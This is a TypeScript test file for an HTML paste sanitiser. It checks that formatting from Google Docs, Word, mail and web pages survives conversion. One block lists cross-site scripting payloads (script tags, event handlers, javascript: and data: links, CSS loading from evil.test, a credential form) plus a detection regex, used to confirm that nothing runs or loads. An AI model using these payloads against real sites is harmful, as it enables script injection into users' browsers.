import { describe, expect, it } from 'vitest';
import {
  bold,
  color,
  heading,
  highlight,
  italic,
  item,
  line,
  link,
  pasted,
  size,
  words,
} from './pasted';

const WEB = 'https://example.org/';
const RED = color('#C00000');
const plain = (type: string) => ({ type });
const at = (align: string, ...content: object[]) => ({
  type: 'paragraph',
  attrs: { align },
  content,
});
const list = (type: string, ...content: object[]) => ({ type, content });

/** Made-up pieces, written the way each program writes them. */
const SAMPLES: readonly [name: string, html: string, kept: object[]][] = [
  [
    'Google Docs: a centered title with a size, and a colored word',
    `<meta charset="utf-8"><b style="font-weight:normal;" id="docs-internal-guid-2">
      <p dir="ltr" style="line-height:1.38;text-align: center;"><span style="font-size:26pt;font-family:Arial,sans-serif;color:#000000;white-space:pre-wrap;">Travel</span></p>
      <p dir="ltr"><span style="font-size:11pt;color:#000000;white-space:pre-wrap;">Book early and </span><span style="font-size:11pt;color:#c00000;font-weight:700;white-space:pre-wrap;">ask first</span></p></b>`,
    [
      at('center', words('Travel', size('huge'))),
      line(words('Book early and '), words('ask first', RED, bold)),
    ],
  ],
  [
    'Google Docs: an indented line, sub and superscript',
    `<b style="font-weight:normal;" id="docs-internal-guid-3"><p style="margin-left: 36pt;"><span style="font-size:11pt">H</span><span style="font-size:0.6em;vertical-align:sub;">2</span><span style="font-size:11pt">O</span></p></b>`,
    [
      {
        ...line(words('H'), words('2', plain('subscript')), words('O')),
        attrs: { indent: 1 },
      },
    ],
  ],
  [
    'Google Docs: strike and underline',
    `<b style="font-weight:normal;" id="docs-internal-guid-4"><p><span style="text-decoration:line-through;">old</span><span style="text-decoration:none;"> </span><span style="text-decoration:underline;">new</span></p></b>`,
    [line(words('old', plain('strike')), words(' '), words('new', plain('underline')))],
  ],
  [
    'Word: styles by class, with its comments',
    `<html xmlns:o="urn:schemas-microsoft-com:office:office"><head><style><!--
      /* Font Definitions */
      @font-face {font-family:"Cambria Math"; panose-1:2 4 5 3 5 4 6 3 2 4;}
      p.MsoNormal, li.MsoNormal {margin:0in; font-size:11.0pt; font-family:"Aptos",sans-serif;}
      span.Alert {color:#C00000; font-weight:bold;}
      --></style></head><body lang=EN-US><!--StartFragment-->
      <p class=MsoNormal>Wear a <span class=Alert>helmet</span><o:p></o:p></p><!--EndFragment--></body></html>`,
    [line(words('Wear a '), words('helmet', RED, bold))],
  ],
  [
    'Word: a justified line and a highlight',
    `<p class=MsoNormal style='text-align:justify'>Keep <span style='background:yellow;mso-highlight:yellow'>calm</span></p>`,
    [at('justify', words('Keep '), words('calm', highlight('#FFFF00')))],
  ],
  [
    'Word: hidden words and a comment are not there',
    `<p class=MsoNormal>Seen<span style='mso-hide:all;display:none'>secret</span></p>`,
    [line(words('Seen'))],
  ],
  [
    'Word: a table with a filled row',
    `<table class=MsoTableGrid border=1><tr style='background:#D9E2F3'><td><p class=MsoNormal align=center style='text-align:center'><b>Who</b></p></td><td><p class=MsoNormal>What</p></td></tr></table>`,
    [
      {
        type: 'table',
        content: [
          {
            type: 'tableRow',
            content: [
              {
                type: 'tableCell',
                attrs: { color: '#D9E2F3' },
                content: [at('center', words('Who', bold))],
              },
              { type: 'tableCell', attrs: { color: '#D9E2F3' }, content: [line(words('What'))] },
            ],
          },
        ],
      },
    ],
  ],
  [
    'a mail: old tags',
    `<center><font size="5" color="#c00000">Notice</font></center><p align="right">May <i>1</i></p>`,
    [
      at('center', words('Notice', RED, size('huge'))),
      at('end', words('May '), words('1', italic)),
    ],
  ],
  [
    'a mail: a line moved in, and lines that are parts',
    `<div dir="ltr">Hello</div><blockquote style="margin:0 0 0 40px;border:none;padding:0px"><div>Moved in</div></blockquote>`,
    [line(words('Hello')), { ...line(words('Moved in')), attrs: { indent: 1 } }],
  ],
  [
    'a mail: words only for the list of mails',
    `<div style="display:none;font-size:1px">Preview words</div><p>Dear all</p>`,
    [line(words('Dear all'))],
  ],
  [
    'a mail: a layout table',
    `<table role="presentation" width="100%"><tr><td align="center"><h1>News</h1><p>We moved.</p></td></tr></table>`,
    [heading(2, words('News')), line(words('We moved.'))],
  ],
  [
    'a mail: a quote',
    `<blockquote style="border-left:1px solid #ccc"><p>You wrote</p></blockquote>`,
    [list('blockquote', line(words('You wrote')))],
  ],
  [
    'a web page: nearly black ink is no color, and a link has the color of ours',
    `<p style="color: rgb(31, 41, 55); font-size: 18px;">Read <a href="${WEB}" style="color: rgb(37, 99, 235);">this</a></p>`,
    [line(words('Read '), words('this', link(WEB)))],
  ],
  [
    'a web page: gray words',
    `<p>Price <span style="color:#6b7280">per month</span></p>`,
    [line(words('Price '), words('per month', color('gray')))],
  ],
  [
    'a dark web page: light words are as all others',
    `<div style="background-color:#0d1117;color:#e6edf3"><p>Light <span style="color:#fff">white</span></p></div>`,
    [line(words('Light white'))],
  ],
  [
    'a web page: code of more lines',
    `<pre class="hl"><code><span style="color:#c00000">if</span> (ok) {\n  go();\n}</code></pre>`,
    [
      line(
        words('if (ok) {', plain('code')),
        plain('hardBreak'),
        words('\u00a0\u00a0go();', plain('code')),
        plain('hardBreak'),
        words('}', plain('code')),
      ),
    ],
  ],
  [
    'a web page: keys and small words',
    `<p>Press <kbd>Esc</kbd> <small>to leave the whole page</small> or stay on the page</p>`,
    [
      line(
        words('Press '),
        words('Esc', plain('code')),
        words(' '),
        words('to leave the whole page', size('small')),
        words(' or stay on the page'),
      ),
    ],
  ],
  [
    'a web page: a check list',
    `<ul class="task-list"><li><input type="checkbox" checked disabled> Done</li><li><input type="checkbox"> Open</li></ul>`,
    [
      list(
        'taskList',
        { type: 'taskItem', attrs: { checked: true }, content: [line(words('Done'))] },
        { type: 'taskItem', attrs: { checked: false }, content: [line(words('Open'))] },
      ),
    ],
  ],
  [
    'a web page: a form keeps its words, not its fields',
    `<form action="https://example.org/steal"><p>Your name</p><input value="typed"><select><option>One</option></select><textarea>long</textarea><button>Send</button></form>`,
    [line(words('Your name'))],
  ],
  [
    'a web page: a line between parts, and a small heading',
    `<h4>Part</h4><hr><p>End</p>`,
    [heading(3, words('Part')), plain('horizontalRule'), line(words('End'))],
  ],
  [
    'source: classes and a style block',
    `<!DOCTYPE html><html><head><title>Rules</title><style>
      body { font-size: 14px; color: #222; }
      h1 { color: #C00000; text-align: center; font-weight: 800; }
      .lead { font-size: 20px } .warn, .stop > b { color: #c00000; }
      p.right { text-align: right } .mark { background: #fff2cc }
      </style></head><body><h1>Rules</h1><p class="lead">Short</p>
      <p>Most of the words on this page are <span class="warn">as usual</span></p>
      <p class="right">See <span class="mark">this</span></p></body></html>`,
    [
      { ...heading(2, words('Rules', RED)), attrs: { level: 2, align: 'center' } },
      line(words('Short', size('large'))),
      line(words('Most of the words on this page are '), words('as usual', RED)),
      at('end', words('See '), words('this', highlight('#FFF2CC'))),
    ],
  ],
  [
    'source: an id wins over a class, and a class over a tag',
    `<style>#one { font-style: italic } .b { font-style: normal; color: #00C000 } p { color: #C00000 }</style><p id="one" class="b">One</p><p>Two</p>`,
    [line(words('One', color('#00C000'), italic)), line(words('Two', RED))],
  ],
  [
    'source: what a part says itself wins, unless a rule insists',
    `<style>p { color: #00C000 } .top { text-align: center !important }</style><p class="top" style="color:#C00000;text-align:right">Own</p>`,
    [at('center', words('Own', RED))],
  ],
  [
    'source: rules for print and for phones stay out',
    `<style>@media print { p { color: #C00000 } } @media (max-width:600px) { .x { display:none } } .y { font-weight: bold }</style><p class="x y">Here</p>`,
    [line(words('Here', bold))],
  ],
  [
    'source: a rule that hides, and one nobody can read',
    `<style>.gone { display: none } p:nope(( { color: red } {{{</style><p>Here<span class="gone">gone</span></p>`,
    [line(words('Here'))],
  ],
  [
    'source: striped rows and cells on one side',
    `<style>tr:nth-child(even) { background-color: #DDEBF7 } td:last-child { text-align: right }</style>
      <table><tr><td>A</td><td>1</td></tr><tr><td>B</td><td>2</td></tr></table>`,
    [
      {
        type: 'table',
        content: [
          {
            type: 'tableRow',
            content: [
              { type: 'tableCell', content: [line(words('A'))] },
              { type: 'tableCell', content: [at('end', words('1'))] },
            ],
          },
          {
            type: 'tableRow',
            content: [
              { type: 'tableCell', attrs: { color: '#DDEBF7' }, content: [line(words('B'))] },
              {
                type: 'tableCell',
                attrs: { color: '#DDEBF7' },
                content: [at('end', words('2'))],
              },
            ],
          },
        ],
      },
    ],
  ],
  [
    'source: lists in lists and a numbered one',
    `<ol><li>First<ul><li>Inside</li></ul></li><li>Second</li></ol>`,
    [
      list(
        'orderedList',
        item(line(words('First')), list('bulletList', item(line(words('Inside'))))),
        item(line(words('Second'))),
      ),
    ],
  ],
  [
    'source: a part of a page with only words',
    `<div>One <strong>two</strong> <em>three</em> <u>four</u> <del>five</del> x<sup>2</sup></div>`,
    [
      line(
        words('One '),
        words('two', bold),
        words(' '),
        words('three', italic),
        words(' '),
        words('four', plain('underline')),
        words(' '),
        words('five', plain('strike')),
        words(' x'),
        words('2', plain('superscript')),
      ),
    ],
  ],
  [
    'a mail: no size around the columns, and one of its own for the words',
    `<div style="display:none;font-size:1px">Filter words</div>
      <table><tr><td style="font-size:0px;padding:10px 25px">
      <div style="font-size:13px">Every employee must lock the screen.</div>
      </td></tr></table><p style="font-size:13px">Next</p>`,
    [line(words('Every employee must lock the screen.')), line(words('Next'))],
  ],
  [
    'a mail: what goes by the size around it, and what is seen again',
    `<div style="font-size:0"><p style="font-size:2em">Gone</p><p style="font-size:16px">Here</p></div>
      <div style="visibility:hidden"><p>Gone</p><p style="visibility:visible">Back</p></div>`,
    [line(words('Here')), line(words('Back'))],
  ],
  [
    'a mail: a new line where the size is nothing, and an old way to say a size',
    `<div style="font-size:0"><font size="3">Lock the door</font><br><font size="3">Report loss</font></div>`,
    [line(words('Lock the door'), { type: 'hardBreak' }, words('Report loss'))],
  ],
  [
    'a mail: words that only say that they are as usual',
    `<p style="visibility:initial">Here</p><div style="visibility:hidden"><p style="visibility:unset">Gone</p></div>`,
    [line(words('Here'))],
  ],
];

/** The order of marks says nothing. */
function inOrder(value: unknown): unknown {
  if (Array.isArray(value)) {
    return value.map(inOrder);
  }
  if (typeof value !== 'object' || value === null) {
    return value;
  }
  const parts = Object.entries(value).map(([name, part]) => [
    name,
    name === 'marks'
      ? (part as object[]).map((mark) => JSON.stringify(mark)).sort()
      : inOrder(part),
  ]);
  return Object.fromEntries(parts);
}

describe('a paste keeps what it looked like', () => {
  it.each(SAMPLES)('%s', (_name, html, kept) => {
    expect(inOrder(pasted(html))).toEqual(inOrder(kept));
  });
});

/** Nothing of these may be left, in whatever way it was hidden. */
const NASTY: readonly [name: string, html: string][] = [
  ['a script', '<p>Safe</p><script>alert(1)</script>'],
  ['a script in a drawing', '<p>Safe</p><svg><script>alert(1)</script><text>alert</text></svg>'],
  ['an event', '<p onmouseover="alert(1)" onclick="alert(1)">Safe</p>'],
  ['a picture that fails', '<p>Safe<img src=x onerror="alert(1)"></p>'],
  ['a link that runs code', '<p><a href="javascript:alert(1)">Safe</a></p>'],
  ['one that hides it', '<p><a href="&#106;ava\tscript&colon;alert(1)">Safe</a></p>'],
  [
    'a link with a page in it',
    '<p><a href="data:text/html,<script>alert(1)</script>">Safe</a></p>',
  ],
  ['an old kind of script', '<p><a href="vbscript:alert(1)">Safe</a></p>'],
  ['a frame', '<p>Safe</p><iframe srcdoc="<script>alert(1)</script>" src="//evil.test"></iframe>'],
  ['a frame dressed as ours', '<p>Safe</p><figure data-embed="javascript:alert(1)"></figure>'],
  ['a video dressed as ours', '<p>Safe</p><figure data-video="data:text/html,alert"></figure>'],
  [
    'a button dressed as ours',
    '<p>Safe</p><figure data-button="javascript:alert(1)" data-label="alert"></figure>',
  ],
  [
    'a color that is code',
    '<p><span data-color="x" data-page-color="red;background:url(//evil.test)">Safe</span></p>',
  ],
  ['a size that is code', '<p><span data-size="huge;position:fixed">Safe</span></p>'],
  [
    'a style that covers the page',
    '<p style="position:fixed;inset:0;background:url(//evil.test/alert)">Safe</p>',
  ],
  [
    'a style block that loads',
    '<style>@import "//evil.test"; p{background:url(//evil.test/alert);color:expression(alert(1))}</style><p>Safe</p>',
  ],
  [
    'a form',
    '<form action="//evil.test"><p>Safe</p><input type="password" value="alert"><button formaction="javascript:alert(1)">alert</button></form>',
  ],
  ['an object', '<p>Safe</p><object data="//evil.test"><embed src="//evil.test">alert</object>'],
  [
    'a base and a refresh',
    '<base href="//evil.test"><meta http-equiv="refresh" content="0;//evil.test"><p>Safe</p>',
  ],
  ['a template', '<p>Safe</p><template><img src=x onerror=alert(1)></template>'],
  ['a tag that is not closed', '<p>Safe</p><img src="x" onerror="alert(1)"'],
  ['one tag inside another', '<p>Safe</p><scr<script>ipt>alert(1)</script>'],
  [
    'a part that says it is ours',
    '<div data-pm-slice="0 0 []"><p onclick="alert(1)">Safe</p><a href="javascript:alert(1)"></a><script>alert(1)</script></div>',
  ],
  [
    'words nobody sees',
    '<p>Safe<span style="font-size:0">alert</span><span style="visibility:hidden">alert</span><span hidden>alert</span></p>',
  ],
];

describe('a paste brings nothing that runs or loads', () => {
  it.each(NASTY)('%s', (name, html) => {
    const kept = pasted(html);
    const said = JSON.stringify(kept);
    expect(said).toContain('Safe');
    // The letters of a tag cut in two may stay, as letters.
    if (name !== 'one tag inside another') {
      expect(said).not.toMatch(/alert/);
    }
    expect(said).not.toMatch(
      /javascript:|vbscript:|data:|evil|onerror|onclick|srcdoc|url\(|position|"(?:embed|video|button|image|script|iframe|style)"/,
    );
  });

  it('loads nothing while it is read', () => {
    const asked: string[] = [];
    const own = Object.getOwnPropertyDescriptor(HTMLImageElement.prototype, 'src');
    Object.defineProperty(HTMLImageElement.prototype, 'src', {
      configurable: true,
      set: (value: string) => asked.push(value),
    });
    pasted('<p>Safe<img src="https://evil.test/a.png"></p>');
    if (own) {
      Object.defineProperty(HTMLImageElement.prototype, 'src', own);
    }
    expect(asked).toEqual([]);
  });

  it('stops at the most rules, however many names one of them has', () => {
    const names = Array.from({ length: 30_000 }, (_, at) => `.a${at}`).join(',');
    const html = `<style>${names}{ color: #C00000 }</style><p class="a1">Safe</p>`;
    const start = performance.now();
    expect(pasted(html)).toEqual([line(words('Safe', RED))]);
    expect(performance.now() - start).toBeLessThan(5000);
  });

  it('reads a very large and a very broken page without stopping', () => {
    const rules = Array.from({ length: 4000 }, (_, at) => `.a${at} { color: #C00000 }`).join('');
    const open = '<!--'.repeat(5000) + '/*'.repeat(5000);
    const html = `<style>${open}${rules}</style><p class="a1">Safe</p>${'<div>'.repeat(300)}`;
    expect(JSON.stringify(pasted(html))).toContain('Safe');
  });
});
